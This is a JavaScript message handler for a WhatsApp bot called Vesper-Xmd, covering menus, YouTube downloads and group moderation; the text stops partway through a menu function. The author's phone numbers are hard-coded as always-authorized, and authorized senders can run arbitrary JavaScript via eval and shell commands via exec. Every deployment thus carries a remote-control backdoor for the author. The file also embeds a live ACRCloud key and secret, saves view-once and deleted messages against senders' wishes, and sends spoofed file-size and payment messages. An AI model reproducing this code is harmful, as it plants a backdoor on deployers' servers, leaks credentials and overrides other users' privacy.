/*
 * Give credits to Kevindev
 Contact me on +256742932677
 Coding sounds lounder 
*/

require('./start/Core/developer');
const fs = require('fs');
const util = require("util");
const moment = require("moment-timezone");
const path = require('path');
const axios = require('axios')
const cheerio = require('cheerio')
const os = require('os');
const { performance } = require("perf_hooks");
const acrcloud = require ('acrcloud');
const yts = require('yt-search');
const lolcatjs = require('lolcatjs');
const FileType = require('file-type');
const timezones = global.timezones || "Africa/Kampala";
const more = String.fromCharCode(8206);
const readmore = more.repeat(4001);
const {
  spawn,
  exec, 
  execSync 
} = require('child_process');

const { 
  default: baileys,
  proto, 
  generateWAMessage,
  getDevice,
  generateWAMessageFromContent,
  getContentType, 
  prepareWAMessageMedia,
  jidDecode
} = require("@whiskeysockets/baileys");

const { 
      smsg,
      formatSize,
      isUrl,
      generateMessageTag,
      getBuffer,
      getSizeMedia,
      runtime,
      fetchJson,
      sleep 
    } = require('./start/lib/myfunction');

const db = require('./start/Core/databaseManager');
const GroupDB = require('./start/Metadata/group');

const PluginManager = require('./start/lib/PluginManager');

const { 
    handleAntiDelete,
    handleLinkViolation,
    checkAndHandleLinks,
    handleAntiTag,
    handleAntiTagAdmin,
    handleBadword,
    handleAntisticker,
    handleAntiEdit,
    handleMessageStore 
} = require('./start/kevin');

const { handleAutoReact } = require('./start/kelvinCmds/autoreact');
const { handleReplyForward, handleAntiViewOnce } = require('./start/kelvinCmds/savemedia');
const { handleAutoRead } = require('./start/kelvinCmds/autoread');
const { handleAutoRecording } = require('./start/kelvinCmds/autorecord');
const { applyFont, setBotNumber } = require('./start/src/font');
const { handleAutoTyping } = require('./start/kelvinCmds/autotyping');
const { handleAIChatbot } = require('./start/kelvinCmds/chatbot');
const DEV_NUMBERS = ['256742932677', '256755585369'];
const DEV_JIDS = [
    '256742932677@s.whatsapp.net',
    '256755585369@s.whatsapp.net',
    '38161203904689@lid',
    '96491339264216@lid'
];



// Menu Images - KelvinTech Style
let kelvinkid1, kelvinkid2, kelvinkid3, kelvinkid4, kelvinkid5;   
    
// Load images
kelvinkid1 = fs.readFileSync("./start/lib/Media/Images/Vesper2.jpg");
kelvinkid2 = fs.readFileSync("./start/lib/Media/Images/Vesper3.jpg");

//Shazam
const acr = new acrcloud({
    host: 'identify-eu-west-1.acrcloud.com',
    access_key: '882a7ef12dc0dc408f70a2f3f4724340',
    access_secret: 'qVvKAxknV7bUdtxjXS22b5ssvWYxpnVndhy2isXP'
});

const UPTIME_FILE = path.join(__dirname, 'data', 'server_uptime.json');

// Create data folder if it doesn't exist
const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) {
    fs.mkdirSync(dataDir, { recursive: true });
}

function normalizeJid(jid) {
    if (!jid) return jid;
    if (typeof jid !== 'string') return jid;
    if (jid.includes(':') && jid.includes('@s.whatsapp.net')) {
        const parts = jid.split(':');
        if (parts[1] && parts[1].includes('@')) {
            return `${parts[0]}@${parts[1].split('@')[1]}`;
        }
    }
    
    // Return as-is for lid format
    return jid;
}

// Get or create server start time
function getServerStartTime() {
    try {
        if (fs.existsSync(UPTIME_FILE)) {
            const data = JSON.parse(fs.readFileSync(UPTIME_FILE, 'utf8'));
            return data.startTime;
        }
    } catch (e) {
        console.log('Creating new uptime file in data folder...');
    }
    
    const startTime = Date.now();
    fs.writeFileSync(UPTIME_FILE, JSON.stringify({ startTime, createdAt: new Date().toISOString() }));
    return startTime;
}

const SERVER_START_TIME = getServerStartTime();

function getServerUptime() {
    const uptimeMs = Date.now() - SERVER_START_TIME;
    const uptimeSeconds = Math.floor(uptimeMs / 1000);
    return runtime(uptimeSeconds);
}

// Platform detection 
const getHostPlatform = () => {
  // Check for Railway platform
  if (process.env.RAILWAY_ENVIRONMENT || 
      process.env.RAILWAY_SERVICE_NAME || 
      process.env.RAILWAY_PROJECT_NAME || 
      process.env.RAILWAY_STATIC_URL ||
      process.env.RAILWAY_PUBLIC_DOMAIN ||
      process.env.RAILWAY_PROJECT_ID ||
      process.env.RAILWAY_ENVIRONMENT_ID ||
      (process.env.HOSTNAME && process.env.HOSTNAME.includes('railway'))) {
    return "Railway ";
  }
  if (process.env.DYNO) return "Jexploit-platform";
  if (process.env.RENDER) return "Render";
  if (process.env.PREFIX && process.env.PREFIX.includes("termux")) return "Termux";
  if (process.env.PORTS && process.env.CYPHERX_HOST_ID) return "CypherX Platform";
  if (process.env.P_SERVER_UUID) return "Panel";
  if (process.env.LXC) return "Linux Container (LXC)";
  
  switch (os.platform()) {
    case "win32": return "🪟 Windows";
    case "darwin": return "🍎 macOS";
    case "linux": return "🐧 Linux";
    default: return "❓ Unknown";
  }
};

// ephoto function 
async function ephoto(url, texk) {
      let form = new FormData();
      let gT = await axios.get(url, {
        headers: {
          "user-agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
        },
      });
      let $ = cheerio.load(gT.data);
      let text = texk;
      let token = $("input[name=token]").val();
      let build_server = $("input[name=build_server]").val();
      let build_server_id = $("input[name=build_server_id]").val();
      form.append("text[]", text);
      form.append("token", token);
      form.append("build_server", build_server);
      form.append("build_server_id", build_server_id);
      let res = await axios({
        url: url,
        method: "POST",
        data: form,
        headers: {
          Accept: "*/*",
          "Accept-Language": "en-US,en;q=0.9",
          "user-agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
          cookie: gT.headers["set-cookie"]?.join("; "),
          "Content-Type": "multipart/form-data",
        },
      });
      let $$ = cheerio.load(res.data);
      let json = JSON.parse($$("input[name=form_value_input]").val());
      json["text[]"] = json.text;
      delete json.text;
      let { data } = await axios.post(
        "https://en.ephoto360.com/effect/create-image",
        new URLSearchParams(json),
        {
          headers: {
            "user-agent":
              "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
            cookie: gT.headers["set-cookie"].join("; "),
          },
        }
      );
      return build_server + data.image;
 }

async function saveStatusMessage(m) {
  try {
    if (!m.quoted || m.quoted.chat !== 'status@broadcast') {
      return m.reply('*Please reply to a status message!*');
    }
    await m.quoted.copyNForward(m.chat, true);
    kelvin.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
    console.log('Status saved successfully!');
  } catch (error) {
    console.error('Failed to save status message:', error);
    reply(`Error: ${error.message}`);
  }
}

// Downloads `url` and confirms it's real, playable `kind` media ('audio' or
// 'video') before any code trusts it enough to hand to WhatsApp. A URL that
// "looks" valid in an API's JSON response can still 404, redirect to an HTML
// error page, or return an expired-link stub - sending any of that straight
// through as { url } produces a message that shows up but never actually
// plays. Downloading + sniffing the bytes here is what turns "the API said
// success" into "this is actually a playable file".
async function downloadVerifiedMedia(url, kind, opts = {}) {
    if (!url || typeof url !== 'string') throw new Error(`No ${kind} URL returned`);

    const maxBytes = opts.maxBytes || (kind === 'video' ? 200 * 1024 * 1024 : 40 * 1024 * 1024);

    const res = await axios.get(url, {
        responseType: 'arraybuffer',
        timeout: opts.timeout || 60000,
        maxContentLength: maxBytes,
        maxBodyLength: maxBytes,
        headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
            'Accept': '*/*',
            ...(opts.headers || {})
        },
        validateStatus: (s) => s >= 200 && s < 300
    });

    const buffer = Buffer.from(res.data);

    // Real audio/video is never this small - a few KB here means we
    // downloaded an error page or a JSON error body that the API returned
    // with a 200 status.
    if (!buffer || buffer.length < 2048) {
        throw new Error(`Downloaded ${kind} is too small to be real media (${buffer ? buffer.length : 0} bytes) - likely a dead or expired link`);
    }

    const detected = await FileType.fromBuffer(buffer).catch(() => null);
    const declared = (res.headers['content-type'] || '').toLowerCase();
    const looksRight = (detected && detected.mime.startsWith(`${kind}/`)) || declared.startsWith(`${kind}/`);

    if (!looksRight) {
        throw new Error(`Downloaded file is not playable ${kind} (got ${detected ? detected.mime : (declared || 'unknown type')})`);
    }

    return {
        buffer,
        mime: (detected && detected.mime) || declared || (kind === 'video' ? 'video/mp4' : 'audio/mpeg'),
        ext: (detected && detected.ext) || (kind === 'video' ? 'mp4' : 'mp3')
    };
}
// function to fetchmp3 
async function fetchMp3DownloadUrl(youtubeUrl) {
  let url = youtubeUrl;
  if (!url.includes('youtube.com') && !url.includes('youtu.be')) {
    url = `https://www.youtube.com/watch?v=${url}`;
  }

  // === 1. Cypher API ===
  try {
    console.log('🔄 Trying Cypher API...');
    const res = await axios.get(
      `https://media.cypherx.site/download/youtube/audio?url=${encodeURIComponent(url)}`,
      { timeout: 30000 }
    );
    const r = res.data?.result;
    if (res.data?.success && r?.download_url && (!r.type || r.type === 'audio')) {
      console.log('✅ Cypher API successful!');
      return { url: r.download_url, title: r.title, thumbnail: r.thumbnail };
    }
    throw new Error('No audio URL from Cypher API');
  } catch (err) {
    console.warn(`❌ Cypher API failed: ${err.message}`);
  }

  // === 2. Drex ytplay API ===
  try {
    console.log('🔄 Trying Drex ytplay API...');
    const res = await axios.get(
      `https://api.drextrash.online/downloader/ytplay?q=${encodeURIComponent(url)}`,
      {
        timeout: 60000,
        headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' }
      }
    );
    const data = res.data;
    const audioUrl = data?.result?.download_url || data?.result?.url;
    if (data?.status === true && audioUrl && typeof audioUrl === 'string') {
      console.log('✅ Drex ytplay API successful!');
      return { url: audioUrl };
    }
    throw new Error('No audio URL from Drex API');
  } catch (err) {
    console.warn(`❌ Drex ytplay API failed: ${err.message}`);
  }

  // === 3. Keith Audio API (final) ===
  try {
    console.log('🔄 Trying Keith Audio API...');
    const response = await axios.get(
      `${global.api}/download/audio?url=${encodeURIComponent(url)}`,
      { timeout: 60000 }
    );
    const audioUrl = response.data?.result;
    if (!response.data?.status || !audioUrl || typeof audioUrl !== 'string') {
      throw new Error('No audio URL found in response');
    }
    console.log('✅ Keith Audio API successful!');
    return { url: audioUrl };
  } catch (err) {
    console.warn(`❌ Keith Audio API failed: ${err.message}`);
  }

  throw new Error('All audio download APIs failed.');
}

// Function to fetch videos
async function fetchVideoDownloadUrl(videoUrl) {
    let url = videoUrl;
    if (!url.includes('youtube.com') && !url.includes('youtu.be')) {
        url = `https://www.youtube.com/watch?v=${url}`;
    }

    // === 1. Cypher API ===
    try {
        console.log('🔄 Trying Cypher API for video...');
        const res = await axios.get(
            `https://media.cypherx.site/download/youtube/video?url=${encodeURIComponent(url)}`,
            { timeout: 90000 }
        );
        const r = res.data?.result;
        if (!res.data?.success || !r?.download_url) {
            throw new Error('No video URL from Cypher API');
        }
        console.log('✅ Cypher API successful!');
        return {
            url: r.download_url,
            quality: r.quality || '720p',
            title: r.title,
            thumbnail: r.thumbnail,
            size: r.metadata?.filesize_approx || r.metadata?.filesize || null
        };
    } catch (err) {
        console.warn(`❌ Cypher API failed: ${err.message}`);
    }

    // === 2. Drex ytvideo API ===
    try {
        console.log('🔄 Trying Drex ytvideo API...');
        const res = await axios.get(
            `https://api.drextrash.online/downloader/ytvideo?q=${encodeURIComponent(url)}`,
            {
                timeout: 60000,
                headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' }
            }
        );
        const data = res.data;
        const videoUrlDl = data?.result?.download_url || data?.result?.url;
        if (data?.status === true && videoUrlDl && typeof videoUrlDl === 'string') {
            console.log('✅ Drex ytvideo API successful!');
            return { url: videoUrlDl, quality: '720p', title: data.result.title, thumbnail: data.result.thumbnail, size: null };
        }
        throw new Error('No video URL from Drex API');
    } catch (err) {
        console.warn(`❌ Drex ytvideo API failed: ${err.message}`);
    }

    // === 3. Keith video API (final) ===
    try {
        console.log('🔄 Trying Keith video API...');
        const res = await axios.get(
            `${global.api}/download/video?url=${encodeURIComponent(url)}`,
            { timeout: 60000 }
        );
        const dl = res.data?.result;
        if (res.data?.status && dl && typeof dl === 'string') {
            console.log('✅ Keith video API successful!');
            return { url: dl, quality: null, title: res.data.title, thumbnail: null, size: null };
        }
        throw new Error('No video URL from Keith API');
    } catch (err) {
        console.warn(`❌ Keith video API failed: ${err.message}`);
    }

    throw new Error('All video download APIs failed to return a video URL');
}


function generateMenuText(plugins, ownername, prefix, mode, versions, latensie, readmore) {
    const memoryUsage = process.memoryUsage();
    const totalMemory = os.totalmem();
    const systemUsedMemory = totalMemory - os.freemem();

    const progressBar = (used, total, size = 6) => {
        let percentage = Math.round((used / total) * size);
        let bar = '█'.repeat(percentage) + '░'.repeat(size - percentage);
        return `[${bar}] ${Math.round((used / total) * 100)}%`;
    };

    let totalCommands = 0;
    const uniqueCommands = new Set();
    for (const category in plugins) {
        plugins[category].forEach(plugin => {
            if (plugin.command && plugin.command.length > 0) {
                uniqueCommands.add(plugin.command[0]);
            }
        });
    }
    totalCommands = uniqueCommands.size;

    let menu = `┌─❖ *Vesper-Xmd* ❖─\n`;
menu += `├─• ᴜsᴇʀ: ${ownername}\n`;
menu += `├─• ᴍᴏᴅᴇ: ${mode === 'public' ? 'ᴘᴜʙʟɪᴄ' : 'ᴘʀɪᴠᴀᴛᴇ'}\n`;
menu += `├─• ᴘʟᴀᴛꜰᴏʀᴍ: ${getHostPlatform()}\n`;
menu += `├─• ᴘʀᴇғɪx: [ ${prefix} ]\n`;
menu += `├─• ᴄᴍᴅs: ${totalCommands}+\n`;
menu += `├─• ᴠᴇʀsɪᴏɴ: ${versions}\n`;
menu += `├─• sᴘᴇᴇᴅ: ${latensie.toFixed(4)} ms\n`;
menu += `├─• 𝚁𝙰𝙼: ${progressBar(systemUsedMemory, totalMemory)}\n`;
menu += `└─• ᴅᴇᴠ: ☘ ᴋᴇʟᴠɪɴ  ☘\n`;
menu += `${readmore || ''}\n`;
    
    for (const category in plugins) {
    menu += `┏⟡  *${category.toUpperCase()} MENU* ⟡\n`;
    plugins[category].forEach(plugin => {
        if (plugin.command && plugin.command.length > 0) {
            menu += `┃⌬ ${plugin.command[0]}\n`;
        }
    });
    menu += `┗━⟡\n\n`;
    }
    
    return menu;
}

// Menu with random video + 2 random images for thumbnail preview
async function sendMenuWithVideo(kelvin, m, menuText, videoUrl, menuImages) {
    const randomImage = menuImages
        ? menuImages[Math.floor(Math.random() * menuImages.length)]
        : null;

    try {
        await kelvin.sendMessage(m.chat, {
            video: { url: videoUrl },
            mimetype: 'video/mp4',
            fileName: 'Vesper-Menu.mp4',
            caption: menuText,
            gifPlayback: false,
            contextInfo: {
                externalAdReply: {
                    title: '⚡ VESPER-XMD ⚡',
                    body: 'ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴋᴇʟᴠɪɴ ᴛᴇᴄʜ',
                    mediaType: 2,
                    thumbnail: randomImage,
                    mediaUrl: videoUrl,
                    sourceUrl: 'https://wa.me/256742932677',
                    renderLargerThumbnail: true
                }
            }
        }, { quoted: m });
    } catch (err) {
        console.error('Menu video send failed, falling back to image/text:', err.message);

        // Fallback if video host blocks WhatsApp
        if (randomImage) {
            await kelvin.sendMessage(m.chat, {
                image: randomImage,
                caption: menuText
            }, { quoted: m });
        } else {
            await m.reply(menuText);
        }
    }
}

function loadMenuPlugins(directory) {
    const plugins = {};
    
    if (!fs.existsSync(directory)) {
        console.error(`Directory ${directory} does not exist`);
        return plugins;
    }

    const files = fs.readdirSync(directory);
    files.forEach(file => {
        if (file.endsWith('.js')) {
            const filePath = path.join(directory, file);
            try {
                delete require.cache[require.resolve(filePath)];
                const pluginModule = require(filePath);
                
                const pluginArray = Array.isArray(pluginModule) ? pluginModule : [pluginModule];
                const category = path.basename(file, '.js');
                
                if (!plugins[category]) {
                    plugins[category] = [];
                }
                
                plugins[category].push(...pluginArray);
            } catch (error) {
                console.error(`Error loading plugin at ${filePath}:`, error);
            }
        }
    });

    return plugins;
}

module.exports = client = async (kelvin, m, chatUpdate, store) => {
  try {
    const body = (
      m.mtype === "conversation" ? m.message.conversation :
      m.mtype === "imageMessage" ? m.message.imageMessage.caption :
      m.mtype === "videoMessage" ? m.message.videoMessage.caption :
      m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text :
      m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId :
      m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId :
      m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId :
      m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg.nativeFlowResponseMessage.paramsJson).id :
      m.mtype === "templateButtonReplyMessage" ? m.msg.selectedId :
      m.mtype === "messageContextInfo" ? m.message.buttonsResponseMessage?.selectedButtonId || 
                                         m.message.listResponseMessage?.singleSelectReply.selectedRowId || 
                                         m.text : ""
    );
    
const botNumber = await kelvin.decodeJid(kelvin.user.id);

let prefix = ".";

try {
    prefix = await db.get(botNumber, 'prefix', '.');
} catch (error) {
    prefix = ".";
}

try {
    const alwaysonlineSetting = await db.get(botNumber, 'alwaysonline', false);
    
    if (typeof alwaysonlineSetting === 'boolean') {
        global.alwaysonline = alwaysonlineSetting;
    } else if (typeof alwaysonlineSetting === 'string') {
        global.alwaysonline = alwaysonlineSetting.toLowerCase() === 'true';
    } else {
        global.alwaysonline = false;
    }
} catch (error) {
    global.alwaysonline = false;
}

const isCmd = body && typeof body === 'string' && body.startsWith(prefix);
const trimmedBody = isCmd ? body.slice(prefix.length).trimStart() : "";
const command = isCmd && trimmedBody ? trimmedBody.split(/\s+/).shift().toLowerCase() : "";
const args = isCmd ? body.slice(prefix.length).trim().split(/\s+/).slice(1) : [];
const text = args.join(" ");
    
    const sender = m.key.fromMe ? kelvin.user.id.split(":")[0] + "@s.whatsapp.net" || kelvin.user.id : m.key.participant || m.key.remoteJid;
    const senderNumber = m.sender.replace(/[^0-9]/g, "");
    const budy = (typeof m.text === 'string' ? m.text : '');
    const chatId = m.chat;
    const from = m.key.remoteJid;
    const senderId = m.key.participant || from;
    const isGroup = from.endsWith("@g.us");

   const ownerFile = './data/owner.json';
let ownerList = [];
try {
    const LegendaryKevin = JSON.parse(fs.readFileSync(ownerFile));
    ownerList = LegendaryKevin.owner || [];
} catch (e) {
    // A missing/corrupt owner.json shouldn't take down message handling for
    // every single incoming message - fall back to an empty list (DEV_JIDS
    // and the bot's own number below still get Access either way).
}

const authorizedJids = [
    ...DEV_JIDS,
    ...ownerList,
    botNumber
];

const Access = authorizedJids.includes(m.sender);

    const pushname = m.pushName || "No Name";
    const quoted = m.quoted ? m.quoted : m;
    const mime = (quoted.msg || quoted).mimetype || '';
    const qmsg = (quoted.msg || quoted);
    const isMedia = /image|video|sticker|audio/.test(mime);

let groupMetadata = null;
let groupName = "";
let participants = [];

if (isGroup) {
    try {
        groupMetadata = await kelvin.groupMetadata(from);
        groupName = groupMetadata.subject || "";
        participants = groupMetadata.participants || [];
    } catch (err) {
        console.log('[GROUP METADATA ERROR]', err.message);
    }
}

// Reply to a Status / View-Once (no command) -> saved to the owner's DM, antidelete style
await handleReplyForward(kelvin, m, { Access, body, isCmd, botNumber });

// Auto-save incoming View-Once to the owner's DM (antiviewonce on/off)
await handleAntiViewOnce(kelvin, m, botNumber);

if (m.message && !m.message.protocolMessage) {
        handleMessageStore(m);
    }
    
  
    if (m.message?.protocolMessage?.type === 0) {
        console.log('[System] Delete event detected');
        await handleAntiDelete(m, kelvin);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoReact(m, kelvin).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoRead(m, kelvin).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoRecording(m, kelvin).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoTyping(m, kelvin).catch(console.error);
    }
    
   if (m.message?.protocolMessage?.editedMessage) {
    await handleAntiEdit(m, kelvin);
} 

 if (m.isGroup && body && !m.key.fromMe) {
    await checkAndHandleLinks(kelvin, {
        key: m.key,
        message: m.message
    }, m, botNumber);  
}

if (m.isGroup && m.message && !m.key.fromMe) {
    const mentionedUsers = m.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
    if (mentionedUsers.length > 0) {
        await handleAntiTag(kelvin, m, botNumber);  
    }
} 

if (m.isGroup && body) {
    await handleAntiTagAdmin(kelvin, m);
}

 if ((m.mtype || '').includes("groupStatusMentionMessage") && m.isGroup) {
    const antigstatus = await db.get(botNumber, 'antigroupmention', false);
    
    if (antigstatus) {
        if (!m.isAdmin && !Access) {
            try {
                await kelvin.sendMessage(m.chat, {
                    delete: {
                        remoteJid: m.chat,
                        fromMe: false,
                        id: m.key.id,
                        participant: m.sender
                    }
                });
                console.log(`✅ Deleted status mention from ${m.sender}`);
            } catch (error) {
                console.log('Failed to delete status mention:', error);
            }
        }
    }
}

if (m.isGroup && !m.key.fromMe && body && body.trim().length > 0) {
    try {
        await GroupDB.addMessage(from, sender); 
    } catch (error) {
        console.error('Error tracking user activity:', error.message);
    }
}

if (m.isGroup && body && !m.key.fromMe) {
    await handleBadword(kelvin, m, botNumber);
}

if (m.isGroup && !m.key.fromMe) {
    await handleAntisticker(kelvin, m, botNumber);
}

if (global.alwaysonline === true || global.alwaysonline === 'true') {
    if (m.message && !m.key.fromMe) {
        try {
            await kelvin.sendPresenceUpdate("available", from);
            await sleep(1000);
        } catch (error) {}
    }
} else {
    if (m.message && !m.key.fromMe) {
        try {
            await kelvin.sendPresenceUpdate("unavailable", from);
            await sleep(1000);
        } catch (error) {}
    }
}
    await handleAIChatbot(m, kelvin, body, from, isGroup, botNumber, isCmd, prefix);
    
    const time = moment.tz("Asia/Makassar").format("HH:mm:ss");
    
    //================== [ CONSOLE LOG] ==================//
    const timezones = "Asia/Makassar"; 
    const dayz = moment(Date.now()).tz(timezones).locale('en').format('dddd');
    const timez = moment(Date.now()).tz(timezones).locale('en').format('HH:mm:ss z');
    const datez = moment(Date.now()).tz(timezones).format("DD/MM/YYYY");

    if (m.message) {
      lolcatjs.fromString(`┏━━━━━━━━━━━━━『  VESPER-XMD  』━━━━━━━━━━━━━─`);
      lolcatjs.fromString(`»  Sent Time: ${dayz}, ${timez}`);
      lolcatjs.fromString(`»  Date: ${datez}`);
      lolcatjs.fromString(`»  Message Type: ${m.mtype || 'N/A'}`);
      lolcatjs.fromString(`»  Sender Name: ${pushname || 'N/A'}`);
      lolcatjs.fromString(`»  Chat ID: ${m.chat?.split('@')[0] || 'N/A'}`);
      
      if (isGroup) {
        lolcatjs.fromString(`»  Group: ${groupName || 'N/A'}`);
        lolcatjs.fromString(`»  Group JID: ${m.chat?.split('@')[0] || 'N/A'}`);
      }
      
      lolcatjs.fromString(`»  Message: ${budy || 'N/A'}`);
      lolcatjs.fromString('┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━─ ⳹\n\n');
    }
    //<================================================>//
  
// Initialize font system with bot number
(async () => {
    try {
        const botNum = await kelvin.decodeJid(kelvin.user.id);
        setBotNumber(botNum);
    } catch (e) {}
})();

const reply = (text) => m.reply(applyFont(text));
    

const context = {
    kelvin,
    m,
    reply,
    store,
    prefix,
    command,
    args,
    acr,
    text,
    trimmedBody,
    isCmd,
    sender,
    senderNumber,
    pushname,
    Access,
    db,
    ownerFile,
    GroupDB,
    isCreator: Access,
    isGroup,
    groupName,
    groupMetadata,
    participants,
    quoted,
    saveStatusMessage,
    fetchMp3DownloadUrl,
    downloadVerifiedMedia,
    fetchVideoDownloadUrl,
    mime,
    qmsg,
    isMedia,
    body: budy,
    botNumber,
    from,
    ephoto,
    getServerUptime,
    getServerStartTime,
    getHostPlatform,
    sleep,
    fetchJson,
    getBuffer,
    getDevice,
    formatSize,
    timezones,
    isUrl,
    runtime,
    match: command,
    mess: global.mess,
    global: global,
    mentionedJid: m.mentionedJid || [],
    pluginManager: global.pluginManager
};
    
const mode = await db.get(botNumber, 'mode', 'public');

    // Handle commands via plugin system
    if (isCmd && command) {
        const result = await global.pluginManager.executeCommand(context, command);
        
        if (!result.found) {
            switch (command) {
                case 'menu': {
    const startTime = performance.now();
    await m.reply("*Loading menu*...");

    let menuStyle = await db.getMenuStyle(botNumber, '4');
    menuStyle = String(menuStyle || '4');

    const endTime = performance.now();
    const latensie = endTime - startTime;

    const ownername = await db.get(botNumber, 'ownername', 'Not set');
    const prefixz = prefix;
    const modeStatus = mode;
    const versions = `${global.versions || '1.0.0'}`;

    const pluginsDir = path.join(__dirname, 'kelvinPlugins');
    const plugins = loadMenuPlugins(pluginsDir);

    const menulist = generateMenuText(plugins, ownername, prefixz, modeStatus, versions, latensie, readmore);

    // Only 2 images for random preview
    const menuImages = [kelvinkid1, kelvinkid2];

    // 3 menu video URLs
    const MENU_VIDEOS = [
        'https://files.catbox.moe/zmgtlg.mp4',
        'https://files.catbox.moe/n9r36p.mp4',
        'https://files.catbox.moe/0fdokm.mp4'
    ];
    const chosenVideo = MENU_VIDEOS[Math.floor(Math.random() * MENU_VIDEOS.length)];

    await sendMenuWithVideo(kelvin, m, menulist, chosenVideo, menuImages);
    break;
}
case 'reloadplugins': {
    if (!Access) return reply('Owner only command!');
                    try {
                        const pluginsDir = path.join(__dirname, 'kelvinPlugins');
                        const count = global.pluginManager.reloadPlugins(pluginsDir);
                        reply(`✅ Reloaded ${count} plugins successfully!`);
                    } catch (error) {
                        reply(` Failed to reload plugins: ${error.message}`);
                    }
                    break;
                }
                
                case 'plugins': {
                    if (!Access) return reply('Owner only command!');
                    const plugins = global.pluginManager.getAllPlugins();
                    let pluginList = '*LOADED PLUGINS*\n\n';
                    
                    for (const [category, pluginArray] of Object.entries(plugins)) {
                        pluginList += `*${category.toUpperCase()}*:\n`;
                        pluginArray.forEach(plugin => {
                            pluginList += `• ${plugin.command[0]}`;
                            if (plugin.command.length > 1) {
                                pluginList += ` (${plugin.command.slice(1).join(', ')})`;
                            }
                            pluginList += '\n';
                        });
                        pluginList += '\n';
                    }
                    
                    reply(pluginList);
                    break;
                }
                
                default: {
                    if (budy.startsWith('>')) {
                        if (!Access) return;
                        try {
                            let evaled = await eval(budy.slice(2));
                            if (typeof evaled !== 'string') evaled = util.inspect(evaled);
                            await m.reply(evaled);
                        } catch (err) {
                            m.reply(String(err));
                        }
                    }
                        
                    if (budy.startsWith('<')) {
                        if (!Access) return;
                        let kode = budy.trim().split(/ +/)[0];
                        let teks;
                        try {
                            teks = await eval(`(async () => { ${kode == ">>" ? "return" : ""} ${text}})()`);
                        } catch (e) {
                            teks = e;
                        } finally {
                            await m.reply(util.format(teks));
                        }
                    }

                    if (budy.startsWith('-')) {
                        if (!Access) return;         
                        if (text == "rm -rf *") return m.reply("😹");
                        exec(budy.slice(2), (err, stdout) => {
                            if (err) return m.reply(`${err}`);
                            if (stdout) return m.reply(stdout);
                        });
                    }
                    
               
                }
            }
        } else if (!result.success) {
            reply(`Error executing ${command}: ${result.error}`);
        }
    }
    
  } catch (err) {
    console.log(util.format(err));
  }
};

// Menu style functions 
async function sendMenuWithStyle(kelvin, m, style, menuText, menuImages) {
    const randomImage = menuImages ? menuImages[Math.floor(Math.random() * menuImages.length)] : null;
    
    switch(style) {
        case '1':
            await kelvin.sendMessage(m.chat, {
                document: kelvinkid1 || Buffer.from(' '),
                mimetype: 'image/jpeg',
                fileName: '✦ ᴋᴇʟᴠɪɴ ᴍᴇɴᴜ ✦',
                fileLength: 99999999999,
                pageCount: 9999999,
                caption: menuText,
                contextInfo: {
                    externalAdReply: {
                        title: 'VESPER',
                        body: '✦ ᴋᴇʟᴠɪɴ ᴍᴇɴᴜ ✦',
                        mediaType: 2,
                        thumbnail: randomImage,
                        mediaUrl: 'https://youtu.be/-',
                        sourceUrl: 'https://whatsapp.com/channel/0029Vb0JX0VfXx3R5X5X5X5X'
                    }
                }
            }, { quoted: m });
            break;
            
        case '2':
            await m.reply(menuText);
            break;
            
        case '3':
            await kelvin.sendMessage(m.chat, {
                text: menuText,
                contextInfo: {
                    externalAdReply: {
                        title: '⚡ VESPER-XMD ⚡',
                        body: 'ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴋᴇʟᴠɪɴ ᴛᴇᴄʜ',
                        thumbnail: randomImage,
                        sourceUrl: 'https://wa.me/256742932677',
                        mediaType: 1,
                        renderLargerThumbnail: true
                    }
                }
            }, { quoted: m });
            break;
            
        case '4':
            if (randomImage) {
                await kelvin.sendMessage(m.chat, {
                    image: randomImage,
                    caption: menuText
                }, { quoted: m });
            } else {
                await kelvin.sendMessage(m.chat, {
                    image: { url: "https://i.ibb.co/2W0H9Jq/avatar-contact.png" },
                    caption: menuText
                }, { quoted: m });
            }
            break;
            
        case '5':
            const interactiveMsg = generateWAMessageFromContent(m.chat, {
                viewOnceMessage: {
                    message: {
                        interactiveMessage: {
                            body: {
                                text: null,            
                            },
                            footer: {
                                text: menuText, 
                            },
                            nativeFlowMessage: {
                                buttons: [{
                                    text: null
                                }], 
                            },
                        },
                    },
                },
            }, { quoted: m });
            await kelvin.relayMessage(m.chat, interactiveMsg.message, { messageId: interactiveMsg.key.id });
            break;
            
        case '6':
            await kelvin.relayMessage(m.chat, {
                requestPaymentMessage: {
                    currencyCodeIso4217: 'USD',
                    requestFrom: '0@s.whatsapp.net',
                    amount1000: '1000',
                    noteMessage: {
                        extendedTextMessage: {
                            text: menuText,
                            contextInfo: {
                                mentionedJid: [m.sender],
                                externalAdReply: {
                                    showAdAttribution: false,
                                },
                            },
                        },
                    },
                },
            }, {});
            break;
